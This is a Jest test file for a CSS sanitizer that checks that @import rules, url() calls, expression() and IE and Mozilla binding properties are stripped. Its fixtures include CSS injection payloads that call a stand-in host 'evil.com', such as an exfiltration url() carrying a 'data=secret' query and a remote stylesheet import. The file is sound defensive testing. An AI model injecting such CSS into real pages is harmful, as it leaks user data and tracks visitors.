/**
 * Licensed to the Apache Software Foundation (ASF) under one
 * or more contributor license agreements.  See the NOTICE file
 * distributed with this work for additional information
 * regarding copyright ownership.  The ASF licenses this file
 * to you under the Apache License, Version 2.0 (the
 * "License"); you may not use this file except in compliance
 * with the License.  You may obtain a copy of the License at
 *
 *   http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing,
 * software distributed under the License is distributed on an
 * "AS IS" BASIS, WITHOUT WARRANTIES OR CONDITIONS OF ANY
 * KIND, either express or implied.  See the License for the
 * specific language governing permissions and limitations
 * under the License.
 */

import sanitizeCss from './sanitizeCss';

test('passes through safe CSS unchanged', () => {
  const css = '.my-class { color: red; font-size: 14px; }';
  expect(sanitizeCss(css)).toBe(css);
});

test('strips @import rules', () => {
  const css = '@import url("https://evil.com/steal.css"); .foo { color: red; }';
  expect(sanitizeCss(css)).toBe(' .foo { color: red; }');
});

test('strips @import with quoted string syntax', () => {
  const css = '@import "https://evil.com/steal.css"; .foo { color: red; }';
  expect(sanitizeCss(css)).toBe(' .foo { color: red; }');
});

test('replaces url() with none', () => {
  const css =
    '.evil { background-image: url(https://evil.com/exfil?data=secret); }';
  expect(sanitizeCss(css)).toBe('.evil { background-image: none; }');
});

test('replaces url() with data: URI', () => {
  const css = '.evil { background: url(data:image/svg+xml;base64,PHN2Zz4=); }';
  expect(sanitizeCss(css)).toBe('.evil { background: none; }');
});

test('removes expression() calls', () => {
  const css = '.ie-hack { width: expression(document.body.clientWidth); }';
  expect(sanitizeCss(css)).toBe('.ie-hack { width: none; }');
});

test('removes behavior: property values', () => {
  const css = '.ie-hack { behavior: url(script.htc); color: blue; }';
  const result = sanitizeCss(css);
  expect(result).not.toContain('behavior');
  expect(result).toContain('color: blue');
});

test('removes -moz-binding: property values', () => {
  const css = '.xbl { -moz-binding: url("chrome://exploit/xbl"); color: red; }';
  const result = sanitizeCss(css);
  expect(result).not.toContain('-moz-binding');
  expect(result).toContain('color: red');
});

test('handles multiple malicious patterns in one string', () => {
  const css = `
    @import url("https://evil.com/steal.css");
    .exfil { background: url(https://evil.com/track); }
    .ie { width: expression(alert(1)); behavior: url(evil.htc); }
    .safe { margin: 10px; padding: 5px; }
  `;
  const result = sanitizeCss(css);
  expect(result).not.toContain('@import');
  expect(result).not.toContain('evil.com');
  expect(result).not.toContain('expression');
  expect(result).not.toContain('behavior');
  expect(result).toContain('margin: 10px');
  expect(result).toContain('padding: 5px');
});

test('is case-insensitive for dangerous patterns', () => {
  const css = '.x { background: URL(https://evil.com); } @IMPORT "evil.css";';
  const result = sanitizeCss(css);
  expect(result).not.toContain('evil.com');
  expect(result).not.toContain('@IMPORT');
});
